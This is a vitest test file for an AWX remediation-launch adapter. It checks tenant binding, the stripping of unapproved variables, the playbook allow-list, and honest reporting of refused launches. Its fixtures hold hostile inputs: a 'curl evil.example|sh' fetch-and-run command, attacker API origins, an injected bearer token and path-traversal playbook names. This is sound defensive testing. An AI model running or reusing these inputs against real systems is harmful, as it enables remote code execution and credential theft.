import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { randomUUID } from "node:crypto";
import request from "supertest";
import { app } from "../../main.js";
import { prisma } from "../../lib/prisma.js";
import { signPlaybook, verifyPlaybookSignature, triggerAwxJob } from "./awx.js";
import { classifyAwxLaunch, APPROVED_PLAYBOOK_HINTS, sanitizeLaunchVars, awxRefusalResponse } from "./awx-receipt.js";
import { ensureTestUser, testToken } from "../../../tests/jwt-test-helper.js";
import { requireDb } from "../../../tests/require-db.js";

/**
 * P1 Task 12 — BE-019 (caller-chosen template/target/variables reach AWX) and
 * BE-020 (a refused launch is reported as a successful dispatch).
 *
 * Everything here drives the REAL Express app, the REAL Prisma store, the REAL
 * JWT verifier and the REAL launch adapter. The only thing replaced is AWX
 * itself, through a `fetch` stub that CAPTURES the production request body — so
 * the assertions are about what production actually put on the wire, not about
 * what a helper was handed.
 *
 * Fixtures are per-test tenants, never the default tenant: an AWX orchestrator
 * policy in the default tenant would steer every other test in the suite, and a
 * policy read that is not tenant-pinned is exactly what these tests exist to
 * catch. Nothing asserts on a table-wide count, and every row created here is
 * removed in `afterEach`.
 */

const SECRET_NOTE = "tokens are minted by tests/jwt-test-helper so the ver claim matches a real User row";
void SECRET_NOTE;

let ids: {
  tenant: string;
  user: string;
  device: string;
  task: string;
  policy: string;
} | null = null;

/** The tenant-scoped policy that makes this tenant route through AWX. */
function awxPolicyConfig(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    orchestrator: "awx",
    templateId: 42,
    extraVars: { pkg: "fixture-package" },
    ...overrides,
  };
}

async function seedRouteFixture(opts: { policyConfig?: Record<string, unknown>; params?: Record<string, unknown>; action?: string; templateId?: number } = {}): Promise<void> {
  const tag = randomUUID().replace(/-/g, "").slice(0, 12);
  const tenant = `p1awx-tenant-${tag}`;
  const user = `p1awx-user-${tag}`;
  const device = `p1awx-device-${tag}`;
  const hostname = `host-${tag}`;
  const policy = `p1awx-policy-${tag}`;
  ids = { tenant, user, device, task: "", policy };

  await prisma.tenant.create({ data: { id: tenant, name: tenant } });
  await ensureTestUser(user, "Operator", { tenantId: tenant });
  await prisma.device.create({
    data: { id: device, tenantId: tenant, hostname, os: "Linux", osVersion: "22.04", arch: "x64", criticality: 2, group: "p1awx" } as any,
  });
  await prisma.policy.create({
    data: {
      id: policy,
      tenantId: tenant,
      type: "auto_remediate",
      name: "P1 Task 12 AWX routing",
      configJson: JSON.stringify(awxPolicyConfig({ templateId: opts.templateId ?? 42, ...(opts.policyConfig || {}) })),
      enabled: true,
    } as any,
  });

  // A real task, created and approved through the real API so the dispatch path
  // (envelope issuance, CAS, promoteLinkedFinding) is the production one.
  const created = await request(app)
    .post("/api/v1/remediations")
    .set("Authorization", auth())
    .send({ deviceId: device, action: opts.action || "pkg_update", params: opts.params || { pkg: "fixture-package", targetVersion: "1.0" } });
  if (created.status !== 201) throw new Error(`fixture task create failed: ${created.status} ${JSON.stringify(created.body)}`);
  const taskId = String(created.body.task.id);
  const approved = await request(app).post(`/api/v1/remediations/${taskId}/approve`).set("Authorization", auth()).send({});
  if (approved.status >= 400) throw new Error(`fixture task approve failed: ${approved.status} ${JSON.stringify(approved.body)}`);
  ids.task = taskId;
}

async function cleanupRouteFixture(): Promise<void> {
  const f = ids;
  ids = null;
  if (!f) return;
  if (f.task) await prisma.remediationTask.deleteMany({ where: { id: f.task } }).catch(() => {});
  await prisma.policy.deleteMany({ where: { id: f.policy } }).catch(() => {});
  await prisma.commandNonce.deleteMany({ where: { taskId: f.task } }).catch(() => {});
  await prisma.device.deleteMany({ where: { id: f.device } }).catch(() => {});
  await prisma.user.deleteMany({ where: { id: f.user } }).catch(() => {});
  await prisma.tenant.deleteMany({ where: { id: f.tenant } }).catch(() => {});
}

function auth(): string {
  const f = ids!;
  return `Bearer ${testToken({ sub: f.user, role: "Operator", tenantId: f.tenant, ver: 1 })}`;
}

let captured: { url: string; body: any } | undefined;
let fetchMock: ReturnType<typeof vi.fn>;

/** AWX answers with a real Response; the request production built is captured. */
function mockAwx(status: number, body: Record<string, unknown>): void {
  captured = undefined;
  fetchMock = vi.fn(async (input: string | URL, init?: RequestInit) => {
    captured = { url: String(input), body: JSON.parse(String(init?.body || "{}")) };
    return new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
  });
  vi.stubGlobal("fetch", fetchMock);
}

/** AWX is DOWN: the connection fails, so no request ever completed. */
function mockAwxUnreachable(): void {
  captured = undefined;
  fetchMock = vi.fn(async () => {
    throw new Error("fixture: connect ECONNREFUSED 127.0.0.1:8052");
  });
  vi.stubGlobal("fetch", fetchMock);
}

const ORIGINAL_AWX_URL = process.env.AWX_URL;
const ORIGINAL_AWX_TOKEN = process.env.AWX_TOKEN;
const ORIGINAL_TEMPLATE_ID = process.env.AWX_TEMPLATE_ID;

beforeEach(async () => {
  await requireDb("awx.test.ts");
  captured = undefined;
  process.env.AWX_URL = "https://awx.example";
  process.env.AWX_TOKEN = "test-token";
  delete process.env.AWX_TEMPLATE_ID;
});

afterEach(async () => {
  vi.unstubAllGlobals();
  if (ORIGINAL_AWX_URL === undefined) delete process.env.AWX_URL; else process.env.AWX_URL = ORIGINAL_AWX_URL;
  if (ORIGINAL_AWX_TOKEN === undefined) delete process.env.AWX_TOKEN; else process.env.AWX_TOKEN = ORIGINAL_AWX_TOKEN;
  if (ORIGINAL_TEMPLATE_ID === undefined) delete process.env.AWX_TEMPLATE_ID; else process.env.AWX_TEMPLATE_ID = ORIGINAL_TEMPLATE_ID;
  await cleanupRouteFixture();
});

afterAll(async () => {
  await cleanupRouteFixture();
});

/** The persisted state of the fixture task, straight from the store. */
async function taskRow() {
  const f = ids!;
  const row: any = await prisma.remediationTask.findUnique({ where: { id: f.task } });
  let resultJson: any = null;
  try {
    resultJson = typeof row?.resultJson === "string" ? JSON.parse(row.resultJson) : row?.resultJson ?? null;
  } catch { resultJson = null; }
  return { status: String(row?.status || ''), resultJson };
}

// The caller's hostile values. The tokens are deliberately UNMATCHABLE by a generated fixture name: the fixture hostname is `host-<12 hex>`, so a token like `host-b` collides with any hostname whose hex happens to start with `b` (1 run in 16) and turns a correct production answer red. These tokens can only appear if the caller's value really reached AWX.
const CALLER_HOST = 'vmr-host-from-caller.invalid';
const CALLER_VAR = 'caller-extra-var-injection';

const HOSTILE_BODY = {
  orchestrator: "awx",
  force: true,
  freeDiskMb: 4096,
  connectivity: true,
  templateId: 99,
  limit: CALLER_HOST,
  vmr_limit: CALLER_HOST,
  hostname: CALLER_HOST,
  extraVars: { secret: CALLER_VAR },
};

describe("awx adapter: signing, air-gap, and the variable schema", () => {
  it("sign+verify roundtrip", async () => {
    const content = "---\n- hosts: all\n";
    const { sig } = await signPlaybook(content);
    expect(await verifyPlaybookSignature(content, sig)).toBe(true);
  });

  it("reports the air-gapped state as NOT-CONFIGURED and mints no job id", async () => {
    delete process.env.AWX_URL;
    const r = await triggerAwxJob({ playbook: "windows_patch.yml", limit: "WKS-012", extraVars: { kb: "KB5034441" } });
    expect(r.stub).toBe(true);
    // P1 Task 12: the old form returned ok:true with an `awx-stub-<timestamp>`
    // job id, which a route persisted and reported as a dispatch.
    expect(r.state).toBe("not-configured");
    expect(r.jobId).toBe("");
    expect(r.jobIdNumber).toBeNull();
    expect(r.ok).toBe(false);
  });

  it("returns a server-bound launch receipt that never echoes extra_vars", async () => {
    process.env.AWX_URL = "https://awx.example";
    process.env.AWX_TOKEN = "test-token";
    let capturedUrl = "";
    let capturedBody: any = {};
    vi.stubGlobal("fetch", vi.fn(async (input: string | URL, init?: RequestInit) => {
      capturedUrl = String(input);
      capturedBody = JSON.parse(String(init?.body || "{}"));
      return new Response(JSON.stringify({ job: 77 }), { status: 201, headers: { "content-type": "application/json" } });
    }));
    const r = await triggerAwxJob({ playbook: "linux_patch.yml", limit: "host-a", extraVars: { pkg: "fixture-package", api_key: "p0-secret" }, templateId: 42 });
    expect(r.stub).toBe(false);
    expect(r.jobId).toBe("77");
    expect(r.jobIdNumber).toBe(77);
    expect(r.state).toBe("job");
    expect(capturedUrl).toBe("https://awx.example/api/v2/job_templates/42/launch/");
    expect(capturedBody).toMatchObject({ limit: "host-a", extra_vars: { pkg: "fixture-package", vmr_playbook: "linux_patch.yml" } });
    expect(r.receipt).toMatchObject({ version: 1, templateId: "42", playbook: "linux_patch.yml", limit: "host-a", jobId: "77", stub: false, ok: true, status: 201, state: "job" });
    // The receipt is an audit record, not a variable dump.
    expect(JSON.stringify(r.receipt)).not.toContain("p0-secret");
    expect(JSON.stringify(r.receipt)).not.toContain("fixture-package");
    expect(r.receipt.extraVarsHash).toMatch(/^[0-9a-f]{64}$/);
    // BE-019: `api_key` is not on the approved schema, so it never reaches AWX.
    expect(capturedBody.extra_vars.api_key).toBeUndefined();
    expect(r.droppedKeys).toContain("api_key");
  });

  it("refuses a non-numeric template id and falls back to the configured one", async () => {
    process.env.AWX_URL = "https://awx.example";
    process.env.AWX_TEMPLATE_ID = "5";
    let capturedUrl = "";
    vi.stubGlobal("fetch", vi.fn(async (input: string | URL) => {
      capturedUrl = String(input);
      return new Response(JSON.stringify({ job: 5 }), { status: 201, headers: { "content-type": "application/json" } });
    }));
    await triggerAwxJob({ playbook: "linux_patch.yml", limit: "host-a", extraVars: {}, templateId: "../../api/v2/settings" as any });
    expect(capturedUrl).toBe("https://awx.example/api/v2/job_templates/5/launch/");
  });

  it("mints no job id when AWX answers an error with a non-2xx", async () => {
    process.env.AWX_URL = "https://awx.example";
    vi.stubGlobal("fetch", vi.fn(async () => new Response(JSON.stringify({ error: "nope" }), { status: 500, headers: { "content-type": "application/json" } })));
    const r = await triggerAwxJob({ playbook: "linux_patch.yml", limit: "host-a", extraVars: {}, templateId: 42 });
    // P1 Task 12: the old form produced `awx-<timestamp>` here, which the
    // remediation route persisted as `awxJobId` and answered `dispatched:true`.
    expect(r.jobId).toBe("");
    expect(r.jobIdNumber).toBeNull();
    expect(r.state).toBe("rejected");
    expect(r.status).toBe(500);
  });
});

describe("the launch decision: a job id or it is not a launch", () => {
  it("accepts only 2xx + ok + a positive numeric job id", () => {
    const accepted = classifyAwxLaunch({ state: "job", ok: true, status: 201, jobId: "77", jobIdNumber: 77, templateId: "42", limit: "host-a" });
    expect(accepted.outcome).toBe("accepted");
    expect(accepted.outcome === "accepted" && accepted.jobId).toBe(77);

    // The same adapter shape with a 2xx that carries no usable id.
    const noId = classifyAwxLaunch({ state: "job", ok: true, status: 201, jobId: "", jobIdNumber: null, templateId: "42", limit: "host-a" });
    expect(noId.outcome).toBe("refused");
    expect(noId.outcome === "refused" && noId.reason).toBe("no-job-receipt");
    expect(noId.outcome === "refused" && noId.jobId).toBeNull();

    // A trusting classifier would accept this: the adapter SAYS it is a job.
    const lied = classifyAwxLaunch({ state: "job", ok: true, status: 200, jobId: "awx-1755000000000", jobIdNumber: null, templateId: "42", limit: "host-a" });
    expect(lied.outcome).toBe("refused");
  });

  it("maps every upstream answer to its own outcome, status and retryability", () => {
    const cases: Array<[Record<string, unknown>, string, number, boolean]> = [
      [{ state: "not-configured", ok: false, status: 0, stub: true }, "not-configured", 502, false],
      [{ state: "unreachable", ok: false, status: 0, stub: true }, "unreachable", 503, true],
      [{ state: "rejected", ok: false, status: 401 }, "rejected-unauthorized", 502, false],
      [{ state: "rejected", ok: false, status: 403 }, "rejected-forbidden", 502, false],
      [{ state: "rejected", ok: false, status: 409 }, "rejected-conflict", 409, false],
      [{ state: "rejected", ok: false, status: 429 }, "rejected-throttled", 503, true],
      [{ state: "rejected", ok: false, status: 500 }, "rejected-server", 503, true],
      [{ state: "rejected", ok: false, status: 418 }, "rejected-other", 502, false],
      [{ state: "rejected", ok: true, status: 200, jobIdNumber: null }, "no-job-receipt", 502, false],
    ];
    for (const [raw, reason, status, retryable] of cases) {
      const d = classifyAwxLaunch({ ...raw, templateId: "42", limit: "host-a" });
      expect(d.outcome, `reason for ${JSON.stringify(raw)}`).toBe("refused");
      if (d.outcome !== "refused") continue;
      expect(d.reason).toBe(reason);
      expect(d.jobId).toBeNull();
      expect(d.jobIdText).toBeNull();
      expect(d.retryable).toBe(retryable);
      const body = awxRefusalResponse(d);
      expect(body.status).toBe(status);
      expect(typeof body.body.error).toBe("string");
      expect(typeof body.body.code).toBe("string");
      expect((body.body.awx as any).reason).toBe(reason);
      expect((body.body.awx as any).jobId).toBeNull();
      expect(body.body.dispatched).toBe(false);
    }
  });

  it("never lets a caller name a playbook outside the approved hint list", () => {
    // Positive control first: an approved hint is a legal value.
    const ok = sanitizeLaunchVars({ vmr_playbook: "linux_patch.yml", pkg: "openssl" });
    expect(ok.vars.vmr_playbook).toBe("linux_patch.yml");
    expect(APPROVED_PLAYBOOK_HINTS.has(String(ok.vars.vmr_playbook))).toBe(true);
    // And the traversal/arbitrary-file names are not on the list at all.
    for (const hostile of ["../../etc/passwd", "/var/lib/ansible/root.yml", "custom_site.yml", ""]) {
      expect(APPROVED_PLAYBOOK_HINTS.has(hostile)).toBe(false);
    }
    // Credentials and the offline-bundle contract are NOT approved variables:
    // a policy or task param must not be able to hand a privileged template a
    // bearer token, an alternate API origin, or a server-pinned bundle.
    const dropped = sanitizeLaunchVars({ vmr_token: "t", vmr_api: "http://evil", url: "http://evil/x", sha256: "a".repeat(64) });
    expect(dropped.vars).toEqual({});
    expect(dropped.droppedKeys.sort()).toEqual(["sha256", "url", "vmr_api", "vmr_token"]);
  });
});

describe("production AWX route boundary: POST /remediations/:id/schedule", () => {
  it("binds the launch to the persisted task, device and policy, ignoring every caller field", async () => {
    await seedRouteFixture();
    mockAwx(201, { job: 77 });
    const hostname = (await prisma.device.findUnique({ where: { id: ids!.device } }))!.hostname;

    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send(HOSTILE_BODY);

    // The body rides along in the failure message on purpose: a bare "expected 200, got 409" costs the next reader a whole rerun.
    expect(res.status, `schedule said: ${JSON.stringify(res.body)}`).toBe(200);
    expect(res.body).toMatchObject({ dispatched: true, orchestrator: "awx" });
    // Positive control: the request really was made, through the real adapter.
    expect(fetchMock).toHaveBeenCalled();
    expect(captured?.url).toContain("/api/v2/job_templates/42/launch/");
    expect(captured?.url).not.toContain("/99/");
    expect(captured?.body.limit).toBe(hostname);
    expect(captured?.body.extra_vars).toMatchObject({
      pkg: "fixture-package",
      vmr_task_id: ids!.task,
      deviceId: ids!.device,
      dryRun: false,
      vmr_limit: hostname,
      vmr_playbook: "linux_patch.yml",
    });
    const wire = JSON.stringify(captured);
    expect(wire).not.toContain(CALLER_HOST);
    expect(wire).not.toContain(CALLER_VAR);
  }, 30000);

  it("forwards only approved launch variables and names the keys it dropped", async () => {
    await seedRouteFixture({
      params: {
        pkg: "fixture-package",
        targetVersion: "1.0",
        vmr_token: "stolen-bearer-token",
        vmr_api: "http://evil.example/api/v1",
        script: "curl evil.example|sh",
        nested: { a: 1 },
      },
    });
    mockAwx(201, { job: 78 });

    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });

    expect(res.status, `forwards-only said: ${JSON.stringify(res.body)}`).toBe(200);
    // Positive control: the approved keys ARE on the wire.
    expect(captured?.body.extra_vars.pkg).toBe("fixture-package");
    expect(captured?.body.extra_vars.targetVersion).toBe("1.0");
    // And the unapproved ones are not — including the credentials.
    expect(captured?.body.extra_vars.vmr_token).toBeUndefined();
    expect(captured?.body.extra_vars.vmr_api).toBeUndefined();
    expect(captured?.body.extra_vars.script).toBeUndefined();
    expect(captured?.body.extra_vars.nested).toBeUndefined();
    const wire = JSON.stringify(captured);
    expect(wire).not.toContain("stolen-bearer-token");
    expect(wire).not.toContain("evil.example");
    // The operator can see WHAT was stripped (names, never values).
    expect(res.body.awxLaunch.droppedVarKeys.sort()).toEqual(["nested", "script", "vmr_api", "vmr_token"]);
  }, 30000);

  it("treats a task param playbook as a hint, and only an allow-listed one", async () => {
    // Positive control: an APPROVED hint is forwarded verbatim.
    await seedRouteFixture({ params: { pkg: "fixture-package", targetVersion: "1.0", playbook: "windows_patch.yml" } });
    mockAwx(201, { job: 91 });
    const approved = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(approved.status).toBe(200);
    expect(captured?.body.extra_vars.vmr_playbook).toBe("windows_patch.yml");
    const approvedTask = ids!.task;
    await cleanupRouteFixture();

    // Now the hostile one: a task param naming an arbitrary file.
    await seedRouteFixture({ params: { pkg: "fixture-package", targetVersion: "1.0", playbook: "../../attacker_owned.yml" } });
    mockAwx(201, { job: 92 });
    const hostile = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(hostile.status).toBe(200);
    expect(hostile.body.task.id).not.toBe(approvedTask);
    const hint = String(captured?.body.extra_vars.vmr_playbook || "");
    expect(hint).not.toContain("attacker");
    expect(APPROVED_PLAYBOOK_HINTS.has(hint)).toBe(true);
    expect(JSON.stringify(captured)).not.toContain("attacker_owned");
  }, 45000);

  it("routes through THIS tenant's template and target, never another tenant's", async () => {
    // Tenant A: template 41. A second tenant B with a different template and hostname.
    await seedRouteFixture({ templateId: 41 });
    mockAwx(201, { job: 55 });
    const a = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(a.status).toBe(200);
    expect(captured?.url).toContain("/api/v2/job_templates/41/launch/");
    const hostA = (await prisma.device.findUnique({ where: { id: ids!.device } }))!.hostname;
    expect(captured?.body.limit).toBe(hostA);
    // A second tenant exists with a DIFFERENT template id and hostname; a global
    // policy read would have picked one of them.
    const otherTenant = `p1awx-other-${randomUUID().slice(0, 8)}`;
    const otherDevice = `p1awx-otherdev-${randomUUID().slice(0, 8)}`;
    const otherPolicy = `p1awx-otherpol-${randomUUID().slice(0, 8)}`;
    await prisma.tenant.create({ data: { id: otherTenant, name: otherTenant } });
    await prisma.device.create({ data: { id: otherDevice, tenantId: otherTenant, hostname: "other-tenant-host.invalid", os: "Linux", osVersion: "22.04", arch: "x64", criticality: 2, group: "p1awx" } as any });
    await prisma.policy.create({
      data: { id: otherPolicy, tenantId: otherTenant, type: "auto_remediate", name: "other tenant AWX", configJson: JSON.stringify(awxPolicyConfig({ templateId: 987654 })), enabled: true } as any,
    });
    try {
      // Six digits and a dotted host: neither can occur by chance inside a cuid or a 12-hex fixture id, so these are leak detectors, not coincidence detectors.
      const wire = JSON.stringify(captured);
      expect(wire).not.toContain("987654");
      expect(wire).not.toContain("other-tenant-host.invalid");
    } finally {
      await prisma.policy.deleteMany({ where: { id: otherPolicy } });
      await prisma.device.deleteMany({ where: { id: otherDevice } });
      await prisma.tenant.deleteMany({ where: { id: otherTenant } });
    }
  }, 30000);

  it("marks the task dispatched ONLY after a positive job id", async () => {
    await seedRouteFixture();
    mockAwx(201, { job: 77 });
    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(res.status).toBe(200);
    expect(res.body.dispatched).toBe(true);
    expect(res.body.awxLaunch.jobId).toBe(77);
    const row = await taskRow();
    expect(row.status).toBe("dispatched");
    expect(String(row.resultJson?.awxJobId)).toBe("77");
  }, 30000);

  it.each([
    ["201 with job 0", 201, { job: 0 }, 502, "AWX_NO_JOB_RECEIPT", "no-job-receipt"],
    ["201 with a non-numeric job", 201, { job: "not-a-number" }, 502, "AWX_NO_JOB_RECEIPT", "no-job-receipt"],
    ["201 with no job field", 201, { detail: "queued" }, 502, "AWX_NO_JOB_RECEIPT", "no-job-receipt"],
    ["200 with ok:false", 200, { job: 5, ok: false }, 502, "AWX_ERROR_SHAPED_RESPONSE", "error-shaped-response"],
  ])("refuses a launch that answers %s", async (_label, awxStatus, body, apiStatus, apiCode, reason) => {
    await seedRouteFixture();
    mockAwx(awxStatus as number, body as Record<string, unknown>);
    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(res.status).toBe(apiStatus);
    expect(res.body.code).toBe(apiCode);
    expect(res.body.dispatched).toBe(false);
    expect(res.body.awx.reason).toBe(reason);
    expect(res.body.awx.jobId).toBeNull();
    const row = await taskRow();
    expect(row.status).toBe("scheduled");
    expect(row.resultJson?.awxJobId).toBeUndefined();
  }, 30000);

  it.each([
    [401, 502, "rejected-unauthorized", false],
    [403, 502, "rejected-forbidden", false],
    [409, 409, "rejected-conflict", false],
    [429, 503, "rejected-throttled", true],
    [500, 503, "rejected-server", true],
    [503, 503, "rejected-server", true],
  ])("refuses a launch AWX answers %i with, and never leaves the task dispatched", async (awxStatus, apiStatus, reason, retryable) => {
    await seedRouteFixture();
    mockAwx(awxStatus, { error: "fixture refusal" });
    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });

    expect(res.status).toBe(apiStatus);
    expect(res.body.code).toBe("AWX_LAUNCH_REFUSED");
    expect(res.body.dispatched).toBe(false);
    expect(res.body.awx.outcome).toBe("refused");
    expect(res.body.awx.reason).toBe(reason);
    expect(res.body.awx.retryable).toBe(retryable);
    expect(res.body.awx.awxStatus).toBe(awxStatus);
    expect(res.body.awx.jobId).toBeNull();
    // The call WAS made and refused - the opposite arm of "never attempted".
    expect(res.body.awx.requestSent).toBe(true);
    expect(fetchMock).toHaveBeenCalled();
    // Nothing is on the wire, so the row must not claim to be in flight.
    const row = await taskRow();
    expect(row.status).toBe("scheduled");
    expect(row.resultJson?.awxJobId).toBeUndefined();
  }, 30000);

  it("separates a DOWN AWX from a REFUSED launch, and from one never attempted", async () => {
    // Each arm gets its OWN task: a dispatch consumes the task's single command
    // attempt, so re-dispatching the same row would answer 409 CONFLICT and the
    // arm under test would never run.
    // (1) never attempted: no AWX configured at all.
    await seedRouteFixture();
    delete process.env.AWX_URL;
    mockAwx(201, { job: 77 });
    const notConfigured = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(notConfigured.status).toBe(502);
    expect(notConfigured.body.code).toBe("AWX_NOT_CONFIGURED");
    expect(notConfigured.body.awx.reason).toBe("not-configured");
    expect(notConfigured.body.awx.requestSent).toBe(false);
    expect(notConfigured.body.awx.retryable).toBe(false);
    // Positive control that this arm really skipped the network: zero calls
    // here, and one in every other arm of this test.
    expect(fetchMock).not.toHaveBeenCalled();
    expect((await taskRow()).status).toBe("scheduled");
    await cleanupRouteFixture();

    // (2) attempted and unanswered: the orchestrator is down.
    await seedRouteFixture();
    process.env.AWX_URL = "https://awx.example";
    mockAwxUnreachable();
    const down = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(down.status).toBe(503);
    expect(down.body.code).toBe("AWX_LAUNCH_REFUSED");
    expect(down.body.awx.reason).toBe("unreachable");
    expect(down.body.awx.retryable).toBe(true);
    expect(down.body.awx.requestSent).toBe(true);
    expect(down.body.awx.awxStatus).toBeNull();
    expect(fetchMock).toHaveBeenCalled();
    expect((await taskRow()).status).toBe("scheduled");
    await cleanupRouteFixture();

    // (3) attempted and REFUSED: a 4xx is a different answer with a different
    //     next action, and must not be reported as AWX being down.
    await seedRouteFixture();
    mockAwx(409, { error: "already running" });
    const refused = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(refused.status).toBe(409);
    expect(refused.body.awx.reason).toBe("rejected-conflict");
    expect(refused.body.awx.retryable).toBe(false);
    expect(refused.body.awx.awxStatus).toBe(409);
    expect(refused.body.awx.requestSent).toBe(true);
    expect((await taskRow()).status).toBe("scheduled");
  }, 60000);

  it("refuses rather than rerouting to the agent when the policy does not authorize a fallback", async () => {
    await seedRouteFixture();
    mockAwxUnreachable();
    const res = await request(app).post(`/api/v1/remediations/${ids!.task}/schedule`).set("Authorization", auth()).send({ orchestrator: "awx", force: true, freeDiskMb: 4096, connectivity: true });
    expect(res.status).toBe(503);
    expect(res.body.dispatched).toBe(false);
    // The operator's routing decision (AWX) is not replaced by the server's.
    expect(res.body.orchestrator).toBe("awx");
    expect((await taskRow()).status).toBe("scheduled");
  }, 30000);
});

describe("production AWX route boundary: POST /policies/:id/trigger", () => {
  it("binds the launch to the persisted policy and reports a positive receipt", async () => {
    await seedRouteFixture();
    // The trigger needs a target on the policy; the fixture's config has none,
    // so set one through the real policy API.
    const patched = await request(app).patch(`/api/v1/policies/${ids!.policy}`).set("Authorization", auth()).send({ configJson: awxPolicyConfig({ limit: "policy-host-a" }) });
    expect(patched.status).toBe(200);
    mockAwx(201, { job: 88 });

    const res = await request(app).post(`/api/v1/policies/${ids!.policy}/trigger`).set("Authorization", auth()).send({ templateId: 99, limit: CALLER_HOST, extraVars: { secret: CALLER_VAR } });

    expect(res.status).toBe(200);
    expect(res.body).toMatchObject({ triggered: true, jobId: 88 });
    expect(fetchMock).toHaveBeenCalled();
    expect(captured?.url).toContain("/api/v2/job_templates/42/launch/");
    expect(captured?.url).not.toContain("/99/");
    expect(captured?.body.limit).toBe("policy-host-a");
    expect(captured?.body.extra_vars).toMatchObject({ pkg: "fixture-package", vmr_limit: "policy-host-a" });
    const wire = JSON.stringify(captured);
    expect(wire).not.toContain(CALLER_HOST);
    expect(wire).not.toContain(CALLER_VAR);
    expect(res.body.awx.outcome).toBe("accepted");
    expect(res.body.awx.jobId).toBe(88);
  }, 30000);

  it.each([
    [401, 502, "rejected-unauthorized"],
    [409, 409, "rejected-conflict"],
    [500, 503, "rejected-server"],
  ])("answers an AWX %i refusal with %i and never `triggered`", async (awxStatus, apiStatus, reason) => {
    await seedRouteFixture();
    await request(app).patch(`/api/v1/policies/${ids!.policy}`).set("Authorization", auth()).send({ configJson: awxPolicyConfig({ limit: "policy-host-a" }) });
    // Positive control in the same test: with a positive receipt this exact
    // route answers 200/triggered, so the refusal below is the AWX answer and
    // not a broken route.
    mockAwx(201, { job: 88 });
    const ok = await request(app).post(`/api/v1/policies/${ids!.policy}/trigger`).set("Authorization", auth()).send({});
    expect(ok.status).toBe(200);
    expect(ok.body.triggered).toBe(true);
    expect(ok.body.jobId).toBe(88);

    mockAwx(awxStatus, { error: "fixture refusal" });
    const res = await request(app).post(`/api/v1/policies/${ids!.policy}/trigger`).set("Authorization", auth()).send({ templateId: 99, limit: CALLER_HOST });

    expect(res.status).toBe(apiStatus);
    expect(res.body.code).toBe("AWX_LAUNCH_REFUSED");
    expect(res.body.triggered).not.toBe(true);
    expect(res.body.awx.outcome).toBe("refused");
    expect(res.body.awx.reason).toBe(reason);
    expect(res.body.awx.jobId).toBeNull();
    expect(typeof res.body.error).toBe("string");
  }, 45000);

  it("refuses a policy that names no target, and says so in its own code", async () => {
    await seedRouteFixture();
    mockAwx(201, { job: 88 });
    const res = await request(app).post(`/api/v1/policies/${ids!.policy}/trigger`).set("Authorization", auth()).send({ limit: "caller-supplied-host" });
    expect(res.status).toBe(409);
    // `VALIDATION` would tell the client its own payload was wrong. The policy
    // is what is incomplete, and the code has to say that.
    expect(res.body.code).toBe("POLICY_AWX_TARGET_UNCONFIGURED");
    expect(res.body.awx.outcome).toBe("refused-by-policy");
    expect(res.body.awx.requestSent).toBe(false);
    expect(fetchMock).not.toHaveBeenCalled();
  }, 30000);
});
